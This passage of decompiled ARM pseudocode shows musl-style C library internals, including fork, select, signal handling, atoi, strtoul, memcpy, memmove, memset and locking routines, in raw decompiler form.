  }
  iVar5 = (**(code **)(DAT_0001e610 + 0x1e524))();
  iVar8 = *(int *)(iVar5 + -0x68);
  iVar2 = _Fork();
  piVar3 = __errno_location();
  iVar7 = *piVar3;
  if ('\0' < cVar1) {
    if (iVar2 == 0) {
      for (; iVar8 != iVar5 + -0x70; iVar8 = *(int *)(iVar8 + 8)) {
        *(undefined4 *)(iVar8 + 0x10) = 0xffffffff;
      }
      puVar4 = (undefined4 *)**(undefined4 **)(iVar6 + DAT_0001e618);
      if (puVar4 != (undefined4 *)0x0) {
        *puVar4 = 0;
        puVar4[1] = 0;
      }
    }
    dummy_0();
    __malloc_atfork(iVar2 == 0);
    iVar6 = 0;
    puVar4 = (undefined4 *)(DAT_0001e614 + 0x1e578);
    do {
      if (*(undefined4 **)*puVar4 != (undefined4 *)0x0) {
        if (iVar2 == 0) {
          **(undefined4 **)*puVar4 = 0;
        }
        else {
          __unlock();
        }
      }
      iVar6 = iVar6 + 1;
      puVar4 = puVar4 + 1;
    } while (iVar6 != 0xb);
    __release_ptc();
    dummy(iVar2 == 0);
  }
  __restore_sigs(auStack_a8);
  dummy(iVar2 == 0);
  if (iVar2 < 0) {
    *piVar3 = iVar7;
  }
  return iVar2;
}

// ---- __select_time64 @ 0001e61c ----

void __select_time64(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                    int *param_5)

{
  longlong lVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int extraout_r2;
  int iVar5;
  uint *puVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  bool bVar10;
  longlong lVar11;
  undefined4 local_40;
  undefined4 local_3c;
  uint local_38;
  int local_34;
  int local_30;
  uint *local_2c;
  
  if (param_5 == (int *)0x0) {
    iVar2 = 0;
    uVar3 = 0;
    uVar7 = 0;
    iVar8 = 0;
  }
  else {
    uVar7 = param_5[1];
    uVar3 = param_5[3];
    iVar2 = param_5[2];
    bVar10 = (int)(uVar7 | uVar3) < 0;
    if (bVar10) {
      iVar2 = -0x16;
    }
    iVar8 = *param_5;
    if (bVar10) goto LAB_0001e76c;
  }
  lVar11 = __aeabi_ldivmod(iVar2,uVar3,DAT_0001e778,0);
  iVar4 = (int)((ulonglong)lVar11 >> 0x20);
  lVar1 = 0x7fffffffffffffff;
  bVar10 = -iVar8 - 1U < (uint)lVar11;
  iVar5 = 0x7fffffff - uVar7;
  iVar2 = DAT_0001e780;
  iVar9 = DAT_0001e77c;
  if ((int)(iVar5 - (iVar4 + (uint)bVar10)) < 0 ==
      (SBORROW4(iVar5,iVar4) != SBORROW4(iVar5 - iVar4,(uint)bVar10))) {
    lVar1 = lVar11 + CONCAT44(uVar7,iVar8);
    uVar3 = (uint)lVar1;
    iVar2 = extraout_r2;
    if ((int)((ulonglong)lVar1 >> 0x20) + (uint)(0x7fffffff < uVar3) == 0) goto LAB_0001e6b0;
    iVar2 = extraout_r2;
    iVar9 = extraout_r2 * 1000;
  }
  uVar3 = (uint)lVar1;
  bVar10 = param_5 == (int *)0x0;
  local_40 = 0;
  if (bVar10) {
    puVar6 = (uint *)0x0;
  }
  else {
    puVar6 = (uint *)(iVar9 >> 0x1f);
    local_34 = (int)((ulonglong)lVar1 >> 0x20);
    local_2c = puVar6;
  }
  local_3c = 8;
  if (!bVar10) {
    puVar6 = &local_38;
  }
  if (!bVar10) {
    local_38 = uVar3;
    local_30 = iVar9;
  }
  iVar8 = __syscall_cp(DAT_0001e784,param_1,param_2,param_3,param_4,puVar6,&local_40);
  if (iVar8 != -0x26) {
LAB_0001e76c:
    __syscall_ret();
    return;
  }
LAB_0001e6b0:
  if (param_5 == (int *)0x0) {
    puVar6 = (uint *)0x0;
  }
  else {
    puVar6 = &local_38;
    local_38 = uVar3;
    local_34 = iVar2;
  }
  __syscall_cp(0x8e,param_1,param_2,param_3,param_4,puVar6,0);
  __syscall_ret();
  return;
}

// ---- __block_all_sigs @ 0001e788 ----

longlong __block_all_sigs(void)

{
  software_interrupt(0);
  return (ulonglong)(DAT_0001e7ac + 0x1e7a8) << 0x20;
}

// ---- __block_app_sigs @ 0001e7b0 ----

longlong __block_app_sigs(void)

{
  software_interrupt(0);
  return (ulonglong)(DAT_0001e7d4 + 0x1e7d0) << 0x20;
}

// ---- __restore_sigs @ 0001e7d8 ----

undefined8 __restore_sigs(undefined4 param_1)

{
  software_interrupt(0);
  return CONCAT44(param_1,2);
}

// ---- kill @ 0001e7f8 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- raise @ 0001e80c ----

int raise(int __sig)

{
  int iVar1;
  undefined1 auStack_90 [128];
  
  __block_app_sigs(auStack_90);
  iVar1 = (**(code **)(DAT_0001e85c + 0x1e834))(*(code **)(DAT_0001e85c + 0x1e834),__sig);
  software_interrupt(0);
  iVar1 = __syscall_ret(*(undefined4 *)(iVar1 + -0x60));
  __restore_sigs(auStack_90);
  return iVar1;
}

// ---- sigaddset @ 0001e860 ----

int sigaddset(sigset_t *__set,int __signo)

{
  int *piVar1;
  uint uVar2;
  
  uVar2 = __signo - 1;
  if ((uVar2 < 0x40) && (2 < __signo - 0x20U)) {
    __set->__val[uVar2 >> 5] = __set->__val[uVar2 >> 5] | 1 << (uVar2 & 0x1f);
    return 0;
  }
  piVar1 = __errno_location();
  *piVar1 = 0x16;
  return -1;
}

// ---- sigemptyset @ 0001e8b0 ----

int sigemptyset(sigset_t *__set)

{
  __set->__val[0] = 0;
  __set->__val[1] = 0;
  return 0;
}

// ---- signal @ 0001e8c4 ----

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  int iVar1;
  _union_1051 local_128 [35];
  _union_1051 local_9c;
  undefined1 auStack_98 [128];
  undefined4 local_18;
  
  memset(auStack_98,0,0x88);
  local_18 = 0x10000000;
  local_9c.sa_handler = __handler;
  iVar1 = sigaction(__sig,(sigaction *)&local_9c,(sigaction *)local_128);
  if (iVar1 < 0) {
    local_128[0] = (_union_1051)0xffffffff;
  }
  return local_128[0].sa_handler;
}

// ---- sigprocmask @ 0001e914 ----

int sigprocmask(int __how,sigset_t *__set,sigset_t *__oset)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = pthread_sigmask(__how,__set,__oset);
  if (iVar1 != 0) {
    piVar2 = __errno_location();
    *piVar2 = iVar1;
    iVar1 = -1;
  }
  return iVar1;
}

// ---- atoi @ 0001e938 ----

int atoi(char *__nptr)

{
  int iVar1;
  uint uVar2;
  byte *pbVar3;
  bool bVar4;
  
  do {
    pbVar3 = (byte *)__nptr;
    uVar2 = (uint)*pbVar3;
    bVar4 = 0x1f < uVar2;
    if (uVar2 != 0x20) {
      bVar4 = 3 < uVar2 - 9;
    }
    __nptr = (char *)(pbVar3 + 1);
  } while (!bVar4 || (uVar2 == 0x20 || uVar2 - 9 == 4));
  bVar4 = false;
  if (uVar2 != 0x2b) {
    if (uVar2 != 0x2d) goto LAB_0001e974;
    bVar4 = true;
  }
  pbVar3 = pbVar3 + 1;
LAB_0001e974:
  iVar1 = 0;
  pbVar3 = pbVar3 + -1;
  while( true ) {
    pbVar3 = pbVar3 + 1;
    if (9 < *pbVar3 - 0x30) break;
    iVar1 = iVar1 * 10 - (*pbVar3 - 0x30);
  }
  if (!bVar4) {
    iVar1 = -iVar1;
  }
  return iVar1;
}

// ---- strtox @ 0001e9a8 ----

void strtox(int param_1,int *param_2,undefined4 param_3)

{
  undefined1 auStack_a8 [4];
  int local_a4;
  undefined4 local_a0;
  int local_7c;
  int local_30;
  
  local_a0 = 0xffffffff;
  local_a4 = param_1;
  local_7c = param_1;
  __shlim(auStack_a8,param_2,0,0);
  __intscan(auStack_a8,param_3,1);
  if (param_2 != (int *)0x0) {
    *param_2 = param_1 + (local_a4 - local_7c) + local_30;
  }
  return;
}

// ---- strtoul @ 0001ea28 ----

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
  ulong uVar1;
  
  uVar1 = strtox();
  return uVar1;
}

// ---- memcpy @ 0001ea44 ----

void * memcpy(void *__dest,void *__src,size_t __n)

{
  uint *puVar1;
  uint *puVar2;
  byte *pbVar3;
  uint *puVar4;
  uint *puVar5;
  byte in_r3;
  uint uVar6;
  uint unaff_r4;
  uint uVar7;
  uint unaff_r5;
  uint uVar8;
  uint unaff_r6;
  uint uVar9;
  uint unaff_r7;
  uint uVar10;
  uint unaff_r8;
  uint uVar11;
  uint unaff_r9;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  byte in_r12;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  bool bVar19;
  bool bVar20;
  
  puVar1 = (uint *)__dest;
  puVar2 = (uint *)__src;
  if (3 < __n) {
    uVar6 = -(int)__src & 3;
    if (uVar6 != 0) {
      bVar20 = SUB41(uVar6 >> 1,0);
      uVar16 = uVar6 << 0x1f;
      bVar19 = (int)uVar16 < 0;
      __n = __n - uVar6;
      if (bVar19) {
        uVar6 = (uint)*__src;
        __src = (uint *)((int)__src + 1);
      }
      if (bVar20) {
        pbVar3 = (byte *)((int)__src + 1);
        unaff_r4 = (uint)(byte)*__src;
        __src = (void *)((int)__src + 2);
        uVar16 = (uint)*pbVar3;
      }
      if (bVar19) {
        puVar1 = (uint *)((int)__dest + 1);
        *(char *)__dest = (char)uVar6;
      }
      if (bVar20) {
        pbVar3 = (byte *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)unaff_r4;
        puVar1 = (uint *)((int)puVar1 + 2);
        *pbVar3 = (byte)uVar16;
      }
    }
    in_r3 = (byte)uVar6;
    in_r12 = (byte)((uint)puVar1 ^ (uint)__src);
    if ((((uint)puVar1 ^ (uint)__src) & 3) == 0) {
      uVar6 = -(int)puVar1 & 0x1c;
      if (uVar6 != 0) {
        if (__n < uVar6) {
          uVar6 = __n & 0x1c;
        }
        bVar20 = SUB41(uVar6 >> 4,0);
        bVar19 = (int)(uVar6 << 0x1c) < 0;
        if (bVar20) {
          unaff_r4 = *__src;
          unaff_r5 = *(uint *)((int)__src + 4);
          unaff_r6 = *(uint *)((int)__src + 8);
          unaff_r7 = *(uint *)((int)__src + 0xc);
          __src = (void *)((int)__src + 0x10);
        }
        if (bVar19) {
          unaff_r8 = *__src;
          unaff_r9 = *(uint *)((int)__src + 4);
          __src = (void *)((int)__src + 8);
        }
        puVar2 = puVar1;
        if (bVar20) {
          *puVar1 = unaff_r4;
          puVar1[1] = unaff_r5;
          puVar1[2] = unaff_r6;
          puVar1[3] = unaff_r7;
          puVar2 = puVar1 + 4;
        }
        if (bVar19) {
          *puVar2 = unaff_r8;
          puVar2[1] = unaff_r9;
          puVar2 = puVar2 + 2;
        }
        puVar1 = puVar2;
        if ((uVar6 & 4) != 0) {
          puVar1 = puVar2 + 1;
          *puVar2 = *__src;
          __src = (uint *)((int)__src + 4);
        }
        __n = __n - uVar6;
      }
      uVar14 = __n - 0x20;
      uVar16 = __n - 0x20;
      while (uVar18 = uVar14, 0x1f < __n) {
        unaff_r4 = *__src;
        unaff_r5 = *(uint *)((int)__src + 4);
        unaff_r6 = *(uint *)((int)__src + 8);
        unaff_r7 = *(uint *)((int)__src + 0xc);
        unaff_r8 = *(uint *)((int)__src + 0x10);
        unaff_r9 = *(uint *)((int)__src + 0x14);
        uVar16 = *(uint *)((int)__src + 0x18);
        uVar14 = *(uint *)((int)__src + 0x1c);
        __src = (void *)((int)__src + 0x20);
        *puVar1 = unaff_r4;
        puVar1[1] = unaff_r5;
        puVar1[2] = unaff_r6;
        puVar1[3] = unaff_r7;
        puVar1[4] = unaff_r8;
        puVar1[5] = unaff_r9;
        puVar1[6] = uVar16;
        puVar1[7] = uVar14;
        puVar1 = puVar1 + 8;
        uVar14 = uVar18 - 0x20;
        uVar16 = uVar18;
        __n = uVar18;
      }
      if ((uVar16 & 0x1f) != 0) {
        bVar19 = (bool)((byte)(uVar16 >> 4) & 1);
        bVar20 = (int)(uVar16 << 0x1c) < 0;
        if (bVar19) {
          unaff_r4 = *__src;
          unaff_r5 = *(uint *)((int)__src + 4);
          unaff_r6 = *(uint *)((int)__src + 8);
          unaff_r7 = *(uint *)((int)__src + 0xc);
          __src = (void *)((int)__src + 0x10);
        }
        if (bVar20) {
          unaff_r8 = *__src;
          unaff_r9 = *(uint *)((int)__src + 4);
          __src = (void *)((int)__src + 8);
        }
        if (bVar19) {
          *puVar1 = unaff_r4;
          puVar1[1] = unaff_r5;
          puVar1[2] = unaff_r6;
          puVar1[3] = unaff_r7;
          puVar1 = puVar1 + 4;
        }
        if (bVar20) {
          *puVar1 = unaff_r8;
          puVar1[1] = unaff_r9;
          puVar1 = puVar1 + 2;
        }
        bVar19 = (bool)((byte)(uVar16 >> 2) & 1);
        bVar20 = (int)(uVar16 << 0x1e) < 0;
        puVar2 = (uint *)__src;
        if (bVar19) {
          puVar2 = (uint *)((int)__src + 4);
          uVar6 = *__src;
        }
        puVar4 = puVar2;
        if (bVar20) {
          puVar4 = (uint *)((int)puVar2 + 2);
          unaff_r4 = (uint)(ushort)*puVar2;
        }
        puVar2 = puVar1;
        if (bVar19) {
          puVar2 = puVar1 + 1;
          *puVar1 = uVar6;
        }
        puVar1 = puVar2;
        if (bVar20) {
          puVar1 = (uint *)((int)puVar2 + 2);
          *(short *)puVar2 = (short)unaff_r4;
        }
        if ((uVar16 & 1) != 0) {
          *(byte *)puVar1 = (byte)*puVar4;
        }
      }
      return __dest;
    }
    puVar2 = (uint *)__src;
    if (3 < __n) {
      uVar14 = -(int)puVar1 & 3;
      uVar6 = uVar14 * 8;
      uVar18 = uVar14 * -8 + 0x20;
      puVar2 = (uint *)((int)__src + 4);
      uVar16 = *__src;
      __n = __n - 4;
      puVar4 = puVar1;
      if ((int)(uVar14 << 0x1f) < 0) {
        puVar4 = (uint *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      if (SUB41(uVar14 >> 1,0)) {
        pbVar3 = (byte *)((int)puVar4 + 1);
        *(byte *)puVar4 = (byte)uVar16;
        puVar4 = (uint *)((int)puVar4 + 2);
        *pbVar3 = (byte)(uVar16 >> 8);
        uVar16 = uVar16 >> 0x10;
      }
      puVar1 = puVar4;
      puVar5 = puVar2;
      if (3 < __n) {
        do {
          puVar4 = puVar1;
          puVar2 = puVar5;
          if (((uint)puVar1 & 0x1c) == 0) goto LAB_0001eba0;
          puVar2 = puVar5 + 1;
          __n = __n - 4;
          uVar7 = *puVar5 << (uVar18 & 0xff) | uVar16;
          uVar16 = *puVar5 >> uVar6;
          puVar4 = puVar1 + 1;
          *puVar1 = uVar7;
          puVar1 = puVar4;
          puVar5 = puVar2;
        } while (3 < __n);
        if (3 < __n) {
LAB_0001eba0:
          uVar7 = __n - 0x20;
          if (0x1f < __n) {
            if (uVar14 == 3) {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 8;
                puVar4[1] = uVar6 >> 0x18 | uVar8 << 8;
                puVar4[2] = uVar8 >> 0x18 | uVar9 << 8;
                puVar4[3] = uVar9 >> 0x18 | uVar10 << 8;
                puVar4[4] = uVar10 >> 0x18 | uVar11 << 8;
                puVar4[5] = uVar11 >> 0x18 | uVar12 << 8;
                puVar4[6] = uVar12 >> 0x18 | uVar13 << 8;
                puVar4[7] = uVar13 >> 0x18 | uVar15 << 8;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 0x18;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
            else if (uVar14 == 1) {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 0x18;
                puVar4[1] = uVar6 >> 8 | uVar8 << 0x18;
                puVar4[2] = uVar8 >> 8 | uVar9 << 0x18;
                puVar4[3] = uVar9 >> 8 | uVar10 << 0x18;
                puVar4[4] = uVar10 >> 8 | uVar11 << 0x18;
                puVar4[5] = uVar11 >> 8 | uVar12 << 0x18;
                puVar4[6] = uVar12 >> 8 | uVar13 << 0x18;
                puVar4[7] = uVar13 >> 8 | uVar15 << 0x18;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 8;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
            else {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 0x10;
                puVar4[1] = uVar6 >> 0x10 | uVar8 << 0x10;
                puVar4[2] = uVar8 >> 0x10 | uVar9 << 0x10;
                puVar4[3] = uVar9 >> 0x10 | uVar10 << 0x10;
                puVar4[4] = uVar10 >> 0x10 | uVar11 << 0x10;
                puVar4[5] = uVar11 >> 0x10 | uVar12 << 0x10;
                puVar4[6] = uVar12 >> 0x10 | uVar13 << 0x10;
                puVar4[7] = uVar13 >> 0x10 | uVar15 << 0x10;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 0x10;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
          }
          uVar6 = 0x20 - uVar18;
          for (__n = uVar7 + 0x20; 3 < __n; __n = __n - 4) {
            uVar7 = *puVar2 << (uVar18 & 0xff) | uVar16;
            uVar16 = *puVar2 >> (uVar6 & 0xff);
            *puVar4 = uVar7;
            puVar4 = puVar4 + 1;
            puVar2 = puVar2 + 1;
          }
        }
      }
      in_r12 = (byte)uVar6;
      bVar20 = (bool)((byte)(uVar18 >> 4) & 1);
      puVar1 = puVar4;
      if ((int)(uVar14 * -0x80000000) < 0) {
        puVar1 = (uint *)((int)puVar4 + 1);
        *(byte *)puVar4 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      puVar4 = puVar1;
      if (bVar20) {
        puVar4 = (uint *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      in_r3 = (byte)uVar16;
      puVar1 = puVar4;
      if (bVar20) {
        puVar1 = (uint *)((int)puVar4 + 1);
        *(byte *)puVar4 = in_r3;
      }
    }
  }
  bVar19 = (bool)((byte)(__n >> 1) & 1);
  uVar6 = __n << 0x1f;
  bVar20 = (int)uVar6 < 0;
  puVar4 = puVar2;
  if (bVar20) {
    puVar4 = (uint *)((int)puVar2 + 1);
    uVar6 = (uint)(byte)*puVar2;
  }
  if (bVar19) {
    in_r3 = (byte)*puVar4;
    in_r12 = *(byte *)((int)puVar4 + 1);
  }
  puVar2 = puVar1;
  if (bVar20) {
    puVar2 = (uint *)((int)puVar1 + 1);
    *(byte *)puVar1 = (byte)uVar6;
  }
  if (bVar19) {
    *(byte *)puVar2 = in_r3;
    *(byte *)((int)puVar2 + 1) = in_r12;
  }
  return __dest;
}

// ---- memmove @ 0001ed48 ----

void * memmove(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  uint uVar4;
  uint uVar5;
  undefined1 *puVar6;
  undefined4 *puVar7;
  uint uVar8;
  undefined4 *puVar9;
  undefined1 *puVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  bool bVar13;
  bool bVar14;
  
  if (__dest != __src) {
    if ((int)__src + (-(int)__dest - __n) <= __n * -2) {
      pvVar1 = memcpy(__dest,__src,__n);
      return pvVar1;
    }
    uVar8 = ((uint)__dest ^ (uint)__src) & 3;
    if (__dest < __src) {
      puVar9 = (undefined4 *)__dest;
      if (uVar8 == 0) {
        if (((uint)__dest & 3) != 0) {
          bVar13 = __n == 0;
          __n = __n - 1;
          puVar3 = (undefined4 *)__dest;
          puVar2 = (undefined4 *)__src;
          if (bVar13) {
            return __dest;
          }
          while( true ) {
            __src = (void *)((int)puVar2 + 1);
            puVar9 = (undefined4 *)((int)puVar3 + 1);
            *(undefined1 *)puVar3 = *(undefined1 *)puVar2;
            if (((uint)puVar9 & 3) == 0) break;
            bVar13 = __n == 0;
            __n = __n - 1;
            puVar3 = puVar9;
            puVar2 = (undefined4 *)__src;
            if (bVar13) {
              return __dest;
            }
          }
        }
        if (3 < __n) {
          puVar3 = (undefined4 *)((int)__src + 4);
          uVar8 = __n - 4;
          bVar13 = puVar3 <= puVar9;
          bVar14 = puVar9 != puVar3;
          if (bVar14) {
            bVar13 = 0x22 < uVar8;
          }
          if (bVar13 && (bVar14 && uVar8 != 0x23)) {
            puVar3 = (undefined4 *)0x1;
          }
          if (!bVar13 || (!bVar14 || uVar8 == 0x23)) {
            puVar3 = (undefined4 *)0x0;
          }
          if ((((uint)puVar9 | (uint)__src) & 7) == 0) {
            uVar4 = (uint)puVar3 & 1;
          }
          else {
            uVar4 = 0;
          }
          uVar8 = uVar8 >> 2;
          if (uVar4 == 0) {
            puVar2 = (undefined4 *)((int)__src + -4);
            puVar3 = puVar9;
            do {
              puVar2 = puVar2 + 1;
              puVar7 = puVar3 + 1;
              *puVar3 = *puVar2;
              puVar3 = puVar7;
            } while (puVar7 != puVar9 + uVar8 + 1);
          }
          else {
            uVar4 = uVar8 + 1;
            puVar3 = (undefined4 *)__src;
            puVar2 = puVar9;
            do {
              uVar11 = *puVar3;
              uVar12 = puVar3[1];
              puVar3 = puVar3 + 2;
              *puVar2 = uVar11;
              puVar2[1] = uVar12;
              puVar2 = puVar2 + 2;
            } while (puVar2 != puVar9 + (uVar4 & 0xfffffffe));
            uVar5 = uVar4 & 0xfffffffe;
            if (uVar4 != uVar5) {
              puVar9[uVar5] = *(undefined4 *)((int)__src + uVar5 * 4);
            }
          }
          __n = __n & 3;
          __src = (void *)((int)__src + (uVar8 + 1) * 4);
          puVar9 = puVar9 + uVar8 + 1;
        }
      }
      if (__n != 0) {
        puVar6 = (undefined1 *)((int)__src + 1);
        uVar8 = __n - 1;
        if (uVar8 < 7 ||
            ((((uint)puVar9 | (uint)__src) & 3) != 0 || (uint)((int)puVar9 - (int)puVar6) < 3)) {
          puVar10 = (undefined1 *)((int)puVar9 + -1);
          while( true ) {
            puVar10 = puVar10 + 1;
            *puVar10 = puVar6[-1];
            if (puVar6 == (undefined1 *)((int)__src + __n)) break;
            puVar6 = puVar6 + 1;
          }
        }
        else {
          puVar2 = (undefined4 *)((int)__src + -4);
          puVar3 = puVar9;
          do {
            puVar2 = puVar2 + 1;
            puVar7 = puVar3 + 1;
            *puVar3 = *puVar2;
            puVar3 = puVar7;
          } while ((undefined4 *)((int)puVar9 + (__n & 0xfffffffc)) != puVar7);
          uVar4 = __n & 0xfffffffc;
          if (__n != uVar4) {
            *(undefined1 *)((int)puVar9 + uVar4) = *(undefined1 *)((int)__src + uVar4);
            if ((uVar8 != uVar4) &&
               (*(undefined1 *)((int)puVar9 + uVar4 + 1) = *(undefined1 *)((int)__src + uVar4 + 1),
               uVar8 - uVar4 != 1)) {
              *(undefined1 *)((int)puVar9 + uVar4 + 2) = *(undefined1 *)((int)__src + uVar4 + 2);
              return __dest;
            }
          }
        }
      }
    }
    else {
      if (uVar8 == 0) {
        puVar6 = (undefined1 *)((int)__dest + __n);
        if (((uint)puVar6 & 3) != 0) {
          uVar8 = __n - 1;
          if (__n == 0) {
            return __dest;
          }
          puVar10 = (undefined1 *)((int)__src + __n);
          while( true ) {
            puVar10 = puVar10 + -1;
            puVar6 = puVar6 + -1;
            *puVar6 = *puVar10;
            __n = uVar8;
            if (((uint)puVar6 & 3) == 0) break;
            bVar13 = uVar8 == 0;
            uVar8 = uVar8 - 1;
            if (bVar13) {
              return __dest;
            }
          }
        }
        if (3 < __n) {
          puVar3 = (undefined4 *)((int)__src + __n);
          puVar9 = (undefined4 *)((int)__dest + __n);
          do {
            puVar3 = puVar3 + -1;
            puVar9 = puVar9 + -1;
            *puVar9 = *puVar3;
          } while (puVar3 != (undefined4 *)((int)__src + ((__n - 4) - (__n - 4 & 0xfffffffc))));
          __n = __n & 3;
        }
      }
      if (__n != 0) {
        puVar6 = (undefined1 *)((int)__src + __n);
        puVar10 = (undefined1 *)((int)__dest + __n);
        do {
          puVar6 = puVar6 + -1;
          puVar10 = puVar10 + -1;
          *puVar10 = *puVar6;
        } while ((undefined1 *)__src != puVar6);
      }
    }
  }
  return __dest;
}

// ---- memset @ 0001f000 ----

void * memset(void *__s,int __c,size_t __n)

{
  undefined1 uVar1;
  int iVar2;
  void *pvVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  code *UNRECOVERED_JUMPTABLE_00;
  uint uVar8;
  
  if (__n == 0) {
    return __s;
  }
  uVar1 = (undefined1)__c;
  *(undefined1 *)__s = uVar1;
  *(undefined1 *)((int)__s + (__n - 1)) = uVar1;
  if (__n < 3) {
    return __s;
  }
  *(undefined1 *)((int)__s + 1) = uVar1;
  *(undefined1 *)((int)__s + 2) = uVar1;
  *(undefined1 *)((int)__s + (__n - 2)) = uVar1;
  *(undefined1 *)((int)__s + (__n - 3)) = uVar1;
  if (__n < 7) {
    return __s;
  }
  *(undefined1 *)((int)__s + 3) = uVar1;
  *(undefined1 *)((int)__s + (__n - 4)) = uVar1;
  if (__n < 9) {
    return __s;
  }
  uVar8 = -(int)__s & 3;
  uVar6 = __n - uVar8 & 0xfffffffc;
  iVar2 = (__c & 0xffU) * 0x1010101;
  uVar7 = (int)__s + uVar8;
  iVar4 = uVar7 + uVar6;
  *(int *)((int)__s + uVar8) = iVar2;
  *(int *)(iVar4 + -4) = iVar2;
  if (uVar6 < 9) {
    return __s;
  }
  *(int *)(uVar7 + 4) = iVar2;
  *(int *)(uVar7 + 8) = iVar2;
  *(int *)(iVar4 + -0xc) = iVar2;
  *(int *)(iVar4 + -8) = iVar2;
  if (uVar6 < 0x19) {
    return __s;
  }
  *(int *)(uVar7 + 0xc) = iVar2;
  *(int *)(uVar7 + 0x10) = iVar2;
  *(int *)(uVar7 + 0x14) = iVar2;
  *(int *)(uVar7 + 0x18) = iVar2;
  *(int *)(iVar4 + -0x1c) = iVar2;
  *(int *)(iVar4 + -0x18) = iVar2;
  *(int *)(iVar4 + -0x14) = iVar2;
  *(int *)(iVar4 + -0x10) = iVar2;
  iVar4 = (uVar7 & 4) + 0x18;
  uVar6 = uVar6 - iVar4;
  iVar4 = uVar7 + iVar4;
  if (uVar6 < 0x20) {
    pvVar3 = (void *)(*UNRECOVERED_JUMPTABLE_00)();
    return pvVar3;
  }
  iVar5 = iVar4 + 0x20;
  do {
    *(int *)(iVar5 + -0x20) = iVar2;
    *(int *)(iVar5 + -0x1c) = iVar2;
    *(int *)(iVar5 + -0x18) = iVar2;
    *(int *)(iVar5 + -0x14) = iVar2;
    *(int *)(iVar5 + -0x10) = iVar2;
    *(int *)(iVar5 + -0xc) = iVar2;
    *(int *)(iVar5 + -8) = iVar2;
    *(int *)(iVar5 + -4) = iVar2;
    iVar5 = iVar5 + 0x20;
  } while (iVar5 != (uVar6 - 0x20 & 0xffffffe0) + iVar4 + 0x40);
  pvVar3 = (void *)(*UNRECOVERED_JUMPTABLE_00)();
  return pvVar3;
}

// ---- strcpy @ 0001f110 ----

char * strcpy(char *__dest,char *__src)

{
  stpcpy(__dest,__src);
  return __dest;
}

// ---- a_cas @ 0001f124 ----

int a_cas(int *param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  puVar1 = (undefined4 *)(DAT_0001f16c + 0x1f140);
  do {
    uVar2 = (*(code *)*puVar1)(param_2,param_3,param_1);
    param_3 = (undefined4)((ulonglong)uVar2 >> 0x20);
    if ((int)uVar2 == 0) {
      return param_2;
    }
  } while (param_2 == *param_1);
  return *param_1;
}

// ---- __lock @ 0001f170 ----

void __lock(int *param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  bool bVar5;
  
  iVar3 = DAT_0001f264;
  cVar1 = *(char *)(DAT_0001f264 + 0x1f183);
  if (cVar1 == '\0') {
    return;
  }
  iVar2 = a_cas(param_1,0,0x80000001);
  if (cVar1 < '\0') {
    *(undefined1 *)(iVar3 + 0x1f183) = 0;
  }
  if (iVar2 == 0) {
    return;
  }
  iVar3 = 10;
  while( true ) {
    iVar4 = iVar2;
    if (iVar2 < 0) {
      iVar4 = iVar2 + 0x7fffffff;
    }
    iVar2 = a_cas(param_1,iVar4,iVar4 + -0x7fffffff);
    if (iVar4 == iVar2) break;
    iVar3 = iVar3 + -1;
    if (iVar3 == 0) {
      do {
        iVar4 = *param_1;
        iVar3 = iVar4 + 1;
        iVar2 = a_cas(param_1,iVar4,iVar3);
      } while (iVar4 != iVar2);
      do {
